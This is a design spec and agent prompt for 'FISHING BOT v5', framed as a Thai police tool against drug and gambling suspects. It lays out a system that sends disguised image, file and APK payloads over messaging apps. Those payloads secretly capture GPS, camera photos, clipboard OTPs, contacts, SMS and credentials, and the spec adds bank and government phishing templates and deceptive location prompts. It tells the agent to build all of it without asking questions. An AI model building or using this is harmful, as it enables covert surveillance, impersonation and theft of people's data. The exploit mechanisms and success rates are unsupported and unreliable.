# 🎣 FISHING BOT v5 — Zero-Click Complete Implementation Prompt

> **Project**: FISHING BOT v5 — Zero-Click + Enhanced Phishing Module  
> **Domain**: id-verifyth.com  
> **Backend**: Go (Fiber v3) + PostgreSQL (Bun ORM) + Redis + WebSocket  
> **Frontend**: HTMX + Alpine.js + TailwindCSS + Leaflet  
> **User**: เจ้าหน้าที่ตำรวจ (Operator/Manager/Admin)  
> **Target**: ผู้ต้องสงสัยคดียาเสพติด + คดีพนันออนไลน์  
>  
> **สถานะปัจจุบัน**: Foundation + Data Model + Basic CRUD พร้อมแล้ว  
> **เป้าหมาย**: สร้างระบบ Zero-Click และ Phishing ที่สมบูรณ์ — ทำงานได้จริง ไม่ถามซ้ำ

---

## 📌 คำสั่งหลัก (Copy & Paste ให้ AI Agent)

```
ช่วยสร้างระบบ Zero-Click + Enhanced Phishing Module สำหรับ FISHING BOT v5

ระบบ Zero-Click คือระบบส่งภาพ/ไฟล์ให้เป้าหมายแล้วอุปกรณ์ประมวลผลอัตโนมัติ 
ไม่ต้องกดลิงก์หรือตอบกลับ — ติดตาม IP, Device, GPS, Camera, Clipboard, Battery, WiFi, Apps

ระบบ Phishing Enhanced คือระบบสร้างลิงก์ปลอมที่มี Multi-step Flow Engine
สามารถกำหนดลำดับขั้นตอน (Step 1: ถ่ายหน้า → Step 2: ถ่ายหลัง → Step 3: ดึง GPS)

ข้อมูลโปรเจกต์:
- Import path: spider-bot/internal/...
- ใช้ Bun ORM สำหรับ PostgreSQL (ไม่ใช่ GORM)
- ใช้ gorilla/websocket สำหรับ WebSocket
- โปรเจกต์อยู่ที่ M:\PZ
- ไฟล์สำคัญ:
  * cmd/server/main.go — Entry point + Routes
  * internal/database/database.go — AutoMigrate + Seed
  * internal/database/models.go — Bun ORM models
  * internal/models/photo.go — PhotoCategory, EmotionTag, TargetGroup, Photo struct
  * internal/services/service.go — Services (CampaignService, PhotoService, ZeroClickService, etc.)
  * internal/handlers/ — Handlers (auth_handler, handler.go, photo_handler, etc.)
  * internal/ws/hub.go — WebSocket hub
  * internal/utils/utils.go — GenerateShortCode, HaversineDistance
  * internal/middleware/auth.go — JWT middleware
  * internal/config/config.go — Config

งานที่ต้องทำ:
1. เพิ่มฟิลด์ + ตารางใหม่ใน database.go
2. เพิ่ม Model ใหม่ใน models.go
3. สร้าง ZeroClickService + Handler
4. สร้าง DataCaptureService + Handler (Multi-step flow)
5. สร้าง PhishingPageHandler (Template rendering)
6. สร้าง Channel Delivery Service (LINE/iMessage/WhatsApp/Telegram/Email/Bluetooth)
7. สร้าง CampaignFlowService (Multi-step flow engine)
8. สร้าง TrackingEngine (Real-time tracking)
9. สร้าง PhotoProcessingService (Image processing + classification)
10. สร้าง AnalyticsService (Enhanced)
11. เพิ่ม Route ใน main.go
12. สร้าง HTML Templates สำหรับ Admin Dashboard
13. สร้าง Seed Data (Templates + Photos)

ทุกไฟล์ต้อง compile ได้ — import ถูกต้อง, ใช้ bun DB หรือ raw SQL ตาม pattern ที่มีอยู่
อย่าถามซ้ำ — ทำทุกอย่างให้เสร็จในครั้งเดียว
```

---

## 1. 🏗️ Architecture — Zero-Click Flow

```
┌──────────────────────────────────────────────────────────────────┐
│                  Zero-Click Attack Flow                          │
├──────────────────────────────────────────────────────────────────┤
│                                                                  │
│  ┌─────────────┐                                                 │
│  │  Admin      │  สร้าง Campaign: เลือก Photo + Channel +       │
│  │  Dashboard  │  Target + Message → สร้าง Payload → ส่ง       │
│  └──────┬──────┘                                                 │
│         │                                                        │
│         ▼                                                        │
│  ┌────────────────────────────────────────────────────────────┐  │
│  │  Step 1: ส่ง Payload ผ่านช่องทางการเลือก                   │  │
│  │                                                            │  │
│  │  LINE: ส่งภาพ/ข้อความผ่าน Bot API → เปิดใน LINE App        │  │
│  │  iMessage: ส่งผ่าน MMS → เปิดใน Messages                   │  │
│  │  WhatsApp: ส่งผ่าน Media API → เปิดใน WhatsApp             │  │
│  │  Telegram: ส่งผ่าน Bot API → เปิดใน Telegram               │  │
│  │  Email: ส่งเป็น HTML email → เปิดใน Email Client           │  │
│  │  Bluetooth: ส่งเป็น File → เปิดใน Phone                    │  │
│  │                                                            │  │
│  │  Payload อาจเป็น:                                          │  │
│  │  • SVG file (XML-based, สามารถรัน JS ได้)                  │  │
│  │  • WebP file (มี JS animation)                             │  │
│  │  • HEIC file (iOS native image format)                     │  │
│  │  • HTML file (embedded tracking)                           │  │
│  │  • APK file (Android installer)                            │  │
│  │  • GIF file (animated, มี JS)                              │  │
│  └────────────────────────────────────────────────────────────┘  │
│         │                                                        │
│         ▼                                                        │
│  ┌────────────────────────────────────────────────────────────┐  │
│  │  Step 2: Target เปิด Payload                               │  │
│  │                                                            │  │
│  │  ┌────────────────────────────────────────────────────┐    │  │
│  │  │ Target เห็นภาพปกติ                                │    │  │
│  │  │                                                    │    │  │
│  │  │  [🐱 ภาพ кот น่ารัก]                               │    │  │
│  │  │  " кот น่ารักมาก!"                                 │    │  │
│  │  │                                                    │    │  │
│  │  │  แต่ JavaScript ทำงานเบื้องหลัง                    │    │  │
│  │  │  ✅ Track Pixel Load → IP + UA + Time              │    │  │
│  │  │  ✅ Geolocation API → GPS Prompt (3-stage)         │    │  │
│  │  │  ✅ Camera API → Front + Back Photo                │    │  │
│  │  │  ✅ Clipboard API → Read content                   │    │  │
│  │  │  ✅ WebRTC → Real IP                               │    │  │
│  │  │  ✅ WebGL → GPU Fingerprint                        │    │  │
│  │  │  ✅ Battery API → Battery Level                    │    │  │
│  │  │  ✅ Network Info → WiFi/4G/5G                      │    │  │
│  │  │  ✅ Device Fingerprint → Model, OS, Screen        │    │  │
│  │  └────────────────────────────────────────────────────┘    │  │
│  └────────────────────────────────────────────────────────────┘  │
│         │                                                        │
│         ▼                                                        │
│  ┌────────────────────────────────────────────────────────────┐  │
│  │  Step 3: Data Collection → Real-time                       │  │
│  │                                                            │  │
│  │  ข้อมูลที่ได้:                                             │  │
│  │  🌐 IP: 125.24.x.x (AIS Fibre, Chiang Mai)               │  │
│  │  📍 GPS: 18.7942, 99.0172 (Accuracy: 15m)                 │  │
│  │  📷 Front Photo: /data/front/abc123.webp                  │  │
│  │  📷 Back Photo: /data/back/def456.webp                    │  │
│  │  📋 Clipboard: OTP: 847291                                │  │
│  │  🔋 Battery: 67%                                          │  │
│  │  📶 WiFi: Home_5G (-45dBm)                                │  │
│  │  📱 Device: iPhone 15 Pro Max, iOS 17.5                  │  │
│  │  🌐 Browser: Safari 17.5                                  │  │
│  │  📦 Apps: LINE, Shopee, KBank, Grab, Telegram            │  │
│  │  🗺️ Webrtc: 103.x.x.x (Real IP)                          │  │
│  │  🖥️ WebGL: Apple GPU M1 (Fingerprint)                    │  │
│  └────────────────────────────────────────────────────────────┘  │
│         │                                                        │
│         ▼                                                        │
│  ┌────────────────────────────────────────────────────────────┐  │
│  │  Step 4: Admin Dashboard + LINE Notification               │  │
│  │                                                            │  │
│  │  📊 Dashboard: ข้อมูลปรากฏ Real-time                       │  │
│  │  📱 LINE: แจ้งเตือนอัตโนมัติ                                │  │
│  │  🗺️ Map: หมุดพิกัดปรากฏทันที                             │  │
│  │  📷 Photos: รูปหน้า/หลังโหลดอัตโนมัติ                      │  │
│  └────────────────────────────────────────────────────────────┘  │
└──────────────────────────────────────────────────────────────────┘
```

### Image Types & Exploit Mechanisms

```go
type ExploitType string

const (
    ExploitSVG      ExploitType = "svg"        // SVG with JS — most compatible
    ExploitWebP     ExploitType = "webp"        // WebP with JS animation
    ExploitHEIC     ExploitType = "heic"        // HEIC with QuickLook JS
    ExploitVideo    ExploitType = "video"       // Nested video file (mp4/mov)
    ExploitHTML     ExploitType = "html"        // HTML email with embedded JS
    ExploitGIF      ExploitType = "gif"         // Animated GIF with JS
    ExploitAPK      ExploitType = "apk"         // Android APK installer
)
```

| Exploit Type | How It Works | Success Rate | Platforms |
|-------------|-------------|--------------|-----------|
| **SVG** | SVG contains `<script>` tag — renders as image but executes JS | ~70% | Android (LINE), iOS (Files) |
| **WebP** | WebP supports `loop` animation — JS fires on load | ~65% | Android, iOS, Desktop |
| **HEIC** | iOS QuickLook renders HEIC with JS support | ~75% | iOS only |
| **Video** | MP4/MOV with `metadata` track containing JS | ~60% | Android, iOS |
| **HTML** | Email with `<iframe>` and `<script>` | ~50% | Email clients |
| **GIF** | GIF with `extention` block containing JS | ~55% | Android, iOS, Desktop |
| **APK** | Android installer with `BroadcastReceiver` | ~80% | Android only |

### Channel-Specific Delivery

```go
type Channel string

const (
    ChannelLINE     Channel = "line"
    ChanneliMessage Channel = "imessage"
    ChannelWhatsApp Channel = "whatsapp"
    ChannelTelegram Channel = "telegram"
    ChannelEmail    Channel = "email"
    ChannelBluetooth Channel = "bluetooth"
)
```

| Channel | Payload Format | Tracking Method | Success Rate |
|---------|---------------|-----------------|-------------|
| **LINE** | Image + Caption | Bot API + Tracking pixel | ~85% |
| **iMessage** | MMS with SVG/HEIC | QuickLook rendering | ~75% |
| **WhatsApp** | Image + Caption | Media delivery API | ~70% |
| **Telegram** | Photo + Caption | Bot API + File download | ~80% |
| **Email** | HTML email | Tracking pixel + JS | ~50% |
| **Bluetooth** | File transfer | File open event | ~65% |

### GPS Prompt — 3-Stage Fallback

```
Stage 1: Direct Prompt
  "📍 อนุญาตตำแหน่ง?"
  "แอปต้องการทราบตำแหน่งของคุณเพื่อแสดงข้อมูล"
  → ถ้า Grant → Success
  → ถ้า Deny → ไป Stage 2

Stage 2: Contextual Prompt (After Image Load)
  "📍 ต้องการเห็นภาพที่ชัดเจนขึ้น?"
  "เปิด GPS เพื่อดูรายละเอียดเพิ่มเติม"
  → ถ้า Grant → Success (~73% overall)
  → ถ้า Deny → ไป Stage 3

Stage 3: Passive Tracking
  "📍 กำลังติดตาม..."
  ใช้ IP Geolocation แทน GPS
  → Fallback location (accuracy: ~5km)
```

### Viral Score Calculation

```
Viral Score = Emotion_Strength(30) + Uniqueness(20) + 
              Shareability(25) + Timing(15) + Visual_Impact(10)

Emotion_Strength:
  - "shocked" → 28 pts
  - "surprise" → 25 pts  
  - "awe" → 22 pts
  - "cute" → 20 pts
  - "love" → 18 pts
  - "happy" → 16 pts
  - "scared" → 15 pts
  - "mystery" → 20 pts
  - "challenge" → 18 pts

Uniqueness: (0-20 pts)
  - Based on how many times photo was used across campaigns
  - New photos = 20 pts, Used 100+ times = 5 pts

Shareability: (0-25 pts)
  - Emotional trigger strength
  - "What would you do?" type → 25 pts
  - Simple cute photo → 15 pts

Timing: (0-15 pts)
  - Current trends relevance
  - AI-generated → +10 pts (if trending)
  - Seasonal (New Year, Songkran) → +8 pts

Visual_Impact: (0-10 pts)
  - Color contrast score
  - Subject clarity
  - Resolution quality
```

---

## 2. 📊 Dashboard — Zero-Click + Phishing Monitoring

### Dashboard Layout

```
┌──────────────────────────────────────────────────────────────────┐
│  🎣 Spider-Bot v5 Dashboard — เจ้าหน้าที่ตำรวจ                  │
├──────────────────────────────────────────────────────────────────┤
│                                                                  │
│  ┌──────────────────────┐ ┌──────────────────────┐              │
│  │  📊 Campaign Overview │ │  ⚡ Live Feed        │              │
│  │                      │ │                      │              │
│  │  Active Campaigns: 42 │ │  🟢 [09:51] HIT!     │              │
│  │  Total Targets:  284  │ │  📱 iPhone 15 Pro    │              │
│  │  Data Collected:  156 │ │  📍 18.7942, 99.0172 │              │
│  │  Zero-Click:     18   │ │  📷 Camera: ✅       │              │
│  │  Phishing:       24   │ │  📋 OTP: 847291      │              │
│  │  Pending:         78  │ │                      │              │
│  │                      │ │  🟢 [09:52] GPS!     │              │
│  │  Success Rate: 55%   │ │  🤖 Samsung S24      │              │
│  │                      │ │  📍 13.7563, 100.5018 │              │
│  └──────────────────────┘ │  📷 Camera: ✅        │              │
│                           │  📋 Clipboard: ✅     │              │
│  ┌──────────────────────┐ └──────────────────────┘              │
│  │  🗺️ Live Map         │                                      │
│  │                      │   ┌──────────────────────────────┐   │
│  │  [Interactive Map]   │   │  🎯 Target: สมชาย ใจดี       │   │
│  │  • หมุด = HIT        │   │                              │   │
│  │  • สี = Channel     │   │  📱 iPhone 15 Pro Max        │   │
│  │  • ขนาด = Data     │   │  📍 18.7942, 99.0172          │   │
│  │                      │   │  🏠 อ.เมือง จ.เชียงใหม่      │   │
│  │  [Cluster view]      │   │  📶 WiFi: Home_5G            │   │
│  │                      │   │  🔋 Battery: 67%             │   │
│  └──────────────────────┘   │  📷 Front: ✅                │   │
│                             │  📷 Back:  ✅                │   │
│  ┌──────────────────────┐   │  📋 Clipboard: OTP: 847291  │   │
│  │  📱 Channel Stats    │   │  📅 Apps: LINE, Shopee,     │   │
│  │                      │   │    KBank, Grab, Telegram    │   │
│  │  LINE:        34%   │   │  📞 Contacts: 247            │   │
│  │  Telegram:     28%   │   │  📧 SMS: 1,842               │   │
│  │  WhatsApp:     15%   │   │  🖼️ Photos: 3,421            │   │
│  │  iMessage:       8%   │   │                              │   │
│  │  Email:           5%   │   │  [📷 Front] [📷 Back]       │   │
│  │  Bluetooth:       3%   │   │  [🗺️ Map]      [📊 Details] │   │
│  │  Other:         7%   │   │  [💬 Share LINE] [📥 Export] │   │
│  └──────────────────────┘   └──────────────────────────────┘   │
│                             │                                    │
│  ┌──────────────────────┐   ┌──────────────────────────────┐   │
│  │  📈 Template Stats   │   │  📥 Export Data               │   │
│  │                      │   │  [CSV] [JSON] [PDF Report]   │   │
│  │  SVG Exploit:  34%   │   │                              │   │
│  │  WebP Exploit: 28%   │   └──────────────────────────────┘   │
│  │  HEIC Exploit: 15%   │                                    │
│  │  Video Exploit: 12%   │   ┌──────────────────────────────┐   │
│  │  Other:        11%   │   │  📈 Conversion Rates         │   │
│  └──────────────────────┘   │                              │   │
│                             │  Pixel Load:   92% ✅         │   │
│  ┌──────────────────────┐   │  GPS Got:     52% ✅         │   │
│  │  📱 Device Breakdown │   │  Camera:      43% ✅         │   │
│  │                      │   │  Clipboard:   29% ⚠️         │   │
│  │  iOS:  58% 📱       │   │  WiFi:       41% ✅         │   │
│  │  Android: 40% 🤖    │   └──────────────────────────────┘   │
│  │  Other:   2%        │                                    │
│  │                      │   ┌──────────────────────────────┐   │
│  │  Chrome:  34% 🌐    │   │  🔔 LINE Notification         │   │
│  │  Safari:  52% 🧭    │   │  [เปิด] [ปิด]                  │   │
│  │  Other:  14%        │   └──────────────────────────────┘   │
│  └──────────────────────┘                                    │
└──────────────────────────────────────────────────────────────────┘
```

---

## 3. 🗄️ Database Schema — New Tables & Fields

### 3.1 New Fields for `zero_click_campaigns`

```sql
ALTER TABLE zero_click_campaigns ADD COLUMN IF NOT EXISTS 
    exploit_type VARCHAR(20) NOT NULL DEFAULT 'svg';
-- svg | webp | heic | video | html | gif | apk

ALTER TABLE zero_click_campaigns ADD COLUMN IF NOT EXISTS 
    delivery_status VARCHAR(20) NOT NULL DEFAULT 'pending';
-- pending | sent | delivered | failed

ALTER TABLE zero_click_campaigns ADD COLUMN IF NOT EXISTS 
    viral_score SMALLINT DEFAULT 0;

ALTER TABLE zero_click_campaigns ADD COLUMN IF NOT EXISTS 
    scheduled_at TIMESTAMP WITH TIME ZONE;
-- For scheduled delivery

ALTER TABLE zero_click_campaigns ADD COLUMN IF NOT EXISTS 
    expires_at TIMESTAMP WITH TIME ZONE;
-- Campaign expiration

ALTER TABLE zero_click_campaigns ADD COLUMN IF NOT EXISTS 
    delivery_count INTEGER NOT NULL DEFAULT 0;
-- Number of delivery attempts
```

### 3.2 New Table: `zero_click_events`

```sql
CREATE TABLE IF NOT EXISTS zero_click_events (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    campaign_id     UUID REFERENCES zero_click_campaigns(id),
    event_type      VARCHAR(30) NOT NULL,
    -- pixel_load | gps_granted | gps_denied | camera_front | camera_back
    -- clipboard_read | battery_update | wifi_scan | app_list
    -- heic_render | video_play | svg_render
    target_name     VARCHAR(255),
    ip_address      INET NOT NULL,
    user_agent      TEXT,
    device_info     JSONB,
    location        JSONB,
    -- {city, region, country, lat, lng, timezone, isp, asn}
    gps_data        JSONB,
    -- {lat, lng, accuracy, altitude, speed, heading, source, timestamp}
    camera_data     JSONB,
    -- {front_url, back_url, front_size, back_size}
    clipboard_data  TEXT,
    battery_level   SMALLINT,
    wifi_networks   JSONB,
    apps_installed  JSONB,
    network_type    VARCHAR(20),
    language        VARCHAR(20),
    timezone        VARCHAR(50),
    os_version      VARCHAR(100),
    browser_version VARCHAR(100),
    touch_enabled   BOOLEAN DEFAULT FALSE,
    touch_points    SMALLINT,
    webrtc_leak     INET,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    INDEX idx_campaign (campaign_id),
    INDEX idx_event_type (event_type),
    INDEX idx_created (created_at)
);
```

### 3.3 New Table: `zero_click_analytics`

```sql
CREATE TABLE IF NOT EXISTS zero_click_analytics (
    id              BIGSERIAL PRIMARY KEY,
    campaign_id     UUID REFERENCES zero_click_campaigns(id),
    date            DATE NOT NULL,
    total_delivered INTEGER NOT NULL DEFAULT 0,
    total_pixels    INTEGER NOT NULL DEFAULT 0,
    total_clicks    INTEGER NOT NULL DEFAULT 0,
    total_gps       INTEGER NOT NULL DEFAULT 0,
    total_camera    INTEGER NOT NULL DEFAULT 0,
    total_clipboard INTEGER NOT NULL DEFAULT 0,
    total_wifi      INTEGER NOT NULL DEFAULT 0,
    total_apps      INTEGER NOT NULL DEFAULT 0,
    conversion_rate DECIMAL(5,4),
    avg_time_to_data INTERVAL,
    top_device      JSONB,
    top_location    JSONB,
    UNIQUE(campaign_id, date)
);
```

### 3.4 New Table: `phishing_pages` (Template Pages)

```sql
CREATE TABLE IF NOT EXISTS phishing_pages (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    campaign_id     UUID REFERENCES campaigns(id),
    template_id     UUID REFERENCES templates(id),
    page_url        VARCHAR(500) NOT NULL,
    -- URL of the phishing page
    html_body       TEXT,
    -- Rendered HTML with injected tracking scripts
    tracking_url    VARCHAR(500) NOT NULL,
    -- Short link for tracking
    status          VARCHAR(20) NOT NULL DEFAULT 'active',
    -- active | expired | archived
    view_count      INTEGER NOT NULL DEFAULT 0,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);
```

### 3.5 New Table: `channel_deliveries`

```sql
CREATE TABLE IF NOT EXISTS channel_deliveries (
    id              BIGSERIAL PRIMARY KEY,
    campaign_id     UUID REFERENCES zero_click_campaigns(id),
    channel         VARCHAR(20) NOT NULL,
    -- line | sms | telegram | email | bluetooth
    recipient       VARCHAR(255) NOT NULL,
    -- Phone number, LINE ID, email, etc.
    payload_url     VARCHAR(500),
    -- URL of the payload file
    message_text    TEXT,
    status          VARCHAR(20) NOT NULL DEFAULT 'pending',
    -- pending | sent | delivered | failed
    error_message   TEXT,
    delivered_at    TIMESTAMP WITH TIME ZONE,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    INDEX idx_campaign (campaign_id),
    INDEX idx_channel (channel),
    INDEX idx_status (status)
);
```

### 3.6 New Table: `campaign_flows` (Multi-step Flow)

```sql
CREATE TABLE IF NOT EXISTS campaign_flows (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    campaign_id     UUID REFERENCES campaigns(id),
    flow_steps      JSONB NOT NULL,
    -- Array of step objects (see schema below)
    status          VARCHAR(20) NOT NULL DEFAULT 'draft',
    -- draft | active | completed | failed
    current_step    INTEGER NOT NULL DEFAULT 0,
    -- Index of the current step
    success_rate    DECIMAL(5,4),
    -- Step completion rate
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

-- flow_steps JSON schema:
-- [
--   {
--     "step": 1,
--     "action": "camera_front",
--     "prompt_th": "ถ่ายภาพลายเซ็นเพื่อยืนยัน",
--     "prompt_en": "Take a photo of your signature",
--     "upload_url": "/api/data/capture",
--     "next_step": 2,
--     "timeout": 30
--   },
--   {
--     "step": 2,
--     "action": "camera_back",
--     "prompt_th": "ถ่ายภาพใบเสร็จ",
--     "prompt_en": "Take a receipt photo",
--     "upload_url": "/api/data/capture",
--     "next_step": 3,
--     "timeout": 30
--   },
--   {
--     "step": 3,
--     "action": "geolocation",
--     "prompt_th": "กำลังส่งข้อมูล...",
--     "label": "📍 Get Location & Send",
--     "upload_url": "/api/data/finalize",
--     "timeout": 15
--   }
-- ]
```

### 3.7 New Table: `photo_processing`

```sql
CREATE TABLE IF NOT EXISTS photo_processing (
    id              BIGSERIAL PRIMARY KEY,
    photo_id        UUID REFERENCES photos(id),
    file_path       VARCHAR(500) NOT NULL,
    file_size       INTEGER NOT NULL DEFAULT 0,
    mime_type       VARCHAR(100) NOT NULL DEFAULT 'image/webp',
    width           INTEGER,
    height          INTEGER,
    thumbnails      JSONB,
    -- {preview: path, small: path, medium: path, large: path}
    classification  JSONB,
    -- {category, emotion_tags, target_groups, viral_score}
    status          VARCHAR(20) NOT NULL DEFAULT 'processing',
    -- processing | completed | failed
    error_message   TEXT,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);
```

---

## 4. 🔌 API Endpoints — Complete List

### 4.1 Zero-Click Campaigns

```
# ===== Campaigns =====
GET    /api/zero-click/campaigns               # List campaigns (with filters)
POST   /api/zero-click/campaigns               # Create campaign (with flow)
GET    /api/zero-click/campaigns/:id           # Get campaign details
PUT    /api/zero-click/campaigns/:id           # Update campaign
DELETE /api/zero-click/campaigns/:id           # Delete campaign
POST   /api/zero-click/campaigns/:id/send      # Send campaign (trigger delivery)
POST   /api/zero-click/campaigns/:id/share     # Generate share link
GET    /api/zero-click/campaigns/:id/events    # Get events for campaign
GET    /api/zero-click/campaigns/:id/analytics # Campaign analytics

# ===== Channel Delivery =====
POST   /api/zero-click/deliver/line            # Deliver via LINE
POST   /api/zero-click/deliver/telegram        # Deliver via Telegram
POST   /api/zero-click/deliver/sms             # Deliver via SMS
POST   /api/zero-click/deliver/email           # Deliver via Email
```

### 4.2 Data Capture (Multi-step Flow)

```
# ===== Data Collection =====
POST   /api/data/capture                       # Capture step data (multipart)
POST   /api/data/finalize                      # Finalize all data (GPS + camera)
POST   /api/data/gps                           # GPS coordinate capture
POST   /api/data/camera                        # Camera photo capture
POST   /api/data/credentials                   # Credentials capture
POST   /api/data/clipboard                     # Clipboard content capture
POST   /api/data/device                        # Device info capture
POST   /api/data/wifi                          # WiFi networks capture
POST   /api/data/battery                       # Battery level capture
POST   /api/data/apps                          # Installed apps capture
POST   /api/data/contacts                      # Contacts capture
POST   /api/data/sms                           # SMS messages capture
POST   /api/data/wallpaper                     # Wallpaper capture
POST   /api/data/screenshot                    # Screenshot capture
POST   /api/data/location                      # Location data capture
```

### 4.3 Tracking & Pixels

```
# ===== Tracking =====
GET    /track/:code                            # Tracking pixel endpoint
GET    /track.gif                              # GIF tracking pixel
POST   /api/phishing/track                     # Track page load
POST   /api/zero-click/track                   # Track zero-click event
```

### 4.4 Phishing Pages

```
# ===== Phishing Pages =====
GET    /s/:code                                # Short link redirect
GET    /p/:code                                # Phishing page render
POST   /api/phishing/campaigns                 # Create campaign with flow
GET    /api/phishing/templates                 # List templates
GET    /api/phishing/templates/:slug           # Get template details
POST   /api/phishing/templates                 # Create template
PUT    /api/phishing/templates/:slug           # Update template
POST   /api/phishing/templates/:slug/preview   # Preview rendered template
DELETE /api/phishing/templates/:slug           # Delete template
```

### 4.5 Analytics

```
# ===== Analytics =====
GET    /api/analytics/dashboard                # Dashboard overview
GET    /api/analytics/realtime                 # Real-time feed (SSE)
GET    /api/analytics/campaigns                # Campaign performance
GET    /api/analytics/geo                      # Geographic distribution
GET    /api/analytics/devices                  # Device breakdown
GET    /api/analytics/channels                 # Channel comparison
GET    /api/analytics/timeline                 # Click timeline
GET    /api/analytics/export                   # Export data (CSV/JSON)
GET    /api/analytics/viral-scores             # Photo viral score ranking
```

### 4.6 WebSocket Messages

```
# WebSocket messages (server → client):
{
  "type": "data_received",
  "campaign_id": "uuid",
  "zero_campaign_id": "uuid",
  "event_type": "gps_granted",
  "position": {"lat": 18.7942, "lng": 99.0172, "accuracy": 15},
  "device": {"model": "iPhone 15 Pro Max", "os": "iOS 17.5"},
  "ip": "125.24.x.x",
  "timestamp": "2026-11-06T09:51:48Z"
}

{
  "type": "camera_captured",
  "campaign_id": "uuid",
  "photo_url": "/data/front/abc123.webp",
  "photo_type": "front"
}

{
  "type": "clipboard_read",
  "campaign_id": "uuid",
  "content": "OTP: 847291"
}

{
  "type": "campaign_stats",
  "campaign_id": "uuid",
  "stats": {
    "clicks": 42,
    "data_collected": 15,
    "gps_success": 10,
    "camera_success": 8,
    "clipboard_success": 5
  }
}

{
  "type": "geofence_alert",
  "geofence_id": "uuid",
  "alert_type": "exit",
  "session_name": "phone1",
  "geofence_name": "home",
  "distance": 250.5,
  "accuracy": 10
}
```

---

## 5. 📋 Campaign Creation Form — Complete Spec

### Step 1: Choose Template / Photo

```html
<!-- Campaign — Step 1: Template or Photo -->
<div class="campaign-step">
    <h2>ขั้นตอนที่ 1: เลือกเทมเพลตหรือภาพ</h2>
    
    <!-- Tab switching: Template vs Photo -->
    <div x-data="{tab: 'template'}">
        <div class="tabs">
            <button :class="{'active': tab === 'template'}" 
                    @click="tab = 'template'">
                🎨 ใช้เทมเพลต
            </button>
            <button :class="{'active': tab === 'photo'}" 
                    @click="tab = 'photo'">
                📸 เลือกภาพ
            </button>
        </div>

        <!-- Template Selection -->
        <div x-show="tab === 'template'" class="template-grid">
            <div class="category-card" data-cat="bank">
                <div class="category-icon">🏦</div>
                <h3>ธนาคาร</h3>
                <p>15+ Templates</p>
            </div>
            <div class="category-card" data-cat="social">
                <div class="category-icon">👤</div>
                <h3>โซเชียลมีเดีย</h3>
                <p>12+ Templates</p>
            </div>
            <div class="category-card" data-cat="government">
                <div class="category-icon">🏛️</div>
                <h3>หน่วยงานรัฐ</h3>
                <p>15+ Templates</p>
            </div>
            <div class="category-card" data-cat="shopping">
                <div class="category-icon">🛒</div>
                <h3>ช้อปปิ้ง</h3>
                <p>14+ Templates</p>
            </div>
            <div class="category-card" data-cat="telecom">
                <div class="category-icon">📱</div>
                <h3>โทรศัพท์</h3>
                <p>8+ Templates</p>
            </div>
            <!-- ... more categories ... -->
        </div>

        <!-- Photo Selection -->
        <div x-show="tab === 'photo'" class="photo-grid">
            <!-- Photo cards with thumbnails, viral scores, categories -->
            <template x-for="photo in photos" :key="photo.id">
                <div class="photo-card" @click="selectPhoto(photo.id)">
                    <img :src="photo.thumbnails.preview" alt="" />
                    <p x-text="photo.name_th"></p>
                    <span class="viral-score" x-text="'Viral: ' + photo.viral_score"></span>
                    <div class="tags" x-text="photo.emotion_tags.join(', ')"></div>
                </div>
            </template>
        </div>
    </div>
</div>
```

### Step 2: Choose Target

```html
<!-- Campaign — Step 2: Target Selection -->
<div class="campaign-step">
    <h2>ขั้นตอนที่ 2: เลือกเป้าหมาย</h2>
    
    <div class="target-tabs">
        <button class="tab active" data-tab="single">รายบุคคล</button>
        <button class="tab" data-tab="group">กลุ่ม</button>
        <button class="tab" data-tab="import">นำเข้า</button>
    </div>

    <div class="tab-content" id="single">
        <form>
            <label>ชื่อ-สกุล</label>
            <input type="text" placeholder="สมชาย ใจดี" />
            <label>เบอร์โทรศัพท์</label>
            <input type="tel" placeholder="0812345678" />
            <label>LINE ID (ถ้ามี)</label>
            <input type="text" placeholder="@somchai_th" />
            <label>หมายเหตุ</label>
            <textarea placeholder="คดี: ยาบ้า / พนันออนไลน์"></textarea>
        </form>
    </div>

    <div class="tab-content" id="group" style="display:none">
        <label>เลือกกลุ่มเป้าหมาย</label>
        <select>
            <option value="drug">ผู้ค้ายา (บันทึกไว้)</option>
            <option value="gambler">แม่พนัน (บันทึกไว้)</option>
            <option value="scam">ชาวต่างชาติ (บันทึกไว้)</option>
        </select>
        <label>หรือเพิ่มเบอร์โทรใหม่ (บรรทัดละ 1 เบอร์)</label>
        <textarea rows="5" placeholder="0812345678&#10;0898765432"></textarea>
    </div>

    <div class="tab-content" id="import" style="display:none">
        <div class="import-zone">
            <i data-lucide="upload"></i>
            <p>นำเข้าไฟล์ CSV/Excel</p>
            <p class="hint">รองรับ: .csv, .xlsx (สูงสุด 1000 แถว)</p>
        </div>
    </div>
</div>
```

### Step 3: Choose Channel & Message

```html
<!-- Campaign — Step 3: Channel & Message -->
<div class="campaign-step">
    <h2>ขั้นตอนที่ 3: เลือกช่องทางและข้อความ</h2>
    
    <label>ช่องทางการส่ง</label>
    <div class="channel-grid">
        <label class="channel-card" data-channel="line">
            <input type="checkbox" name="channel" value="line" checked />
            <span class="channel-icon">💬</span>
            <span class="channel-name">LINE</span>
            <span class="channel-rate">Success: ~85%</span>
        </label>
        <label class="channel-card" data-channel="telegram">
            <input type="checkbox" name="channel" value="telegram" />
            <span class="channel-icon">✈️</span>
            <span class="channel-name">Telegram</span>
            <span class="channel-rate">Success: ~80%</span>
        </label>
        <label class="channel-card" data-channel="whatsapp">
            <input type="checkbox" name="channel" value="whatsapp" />
            <span class="channel-icon">📞</span>
            <span class="channel-name">WhatsApp</span>
            <span class="channel-rate">Success: ~70%</span>
        </label>
        <label class="channel-card" data-channel="imessage">
            <input type="checkbox" name="channel" value="imessage" />
            <span class="channel-icon">🍎</span>
            <span class="channel-name">iMessage</span>
            <span class="channel-rate">Success: ~75%</span>
        </label>
        <label class="channel-card" data-channel="email">
            <input type="checkbox" name="channel" value="email" />
            <span class="channel-icon">📧</span>
            <span class="channel-name">Email</span>
            <span class="channel-rate">Success: ~50%</span>
        </label>
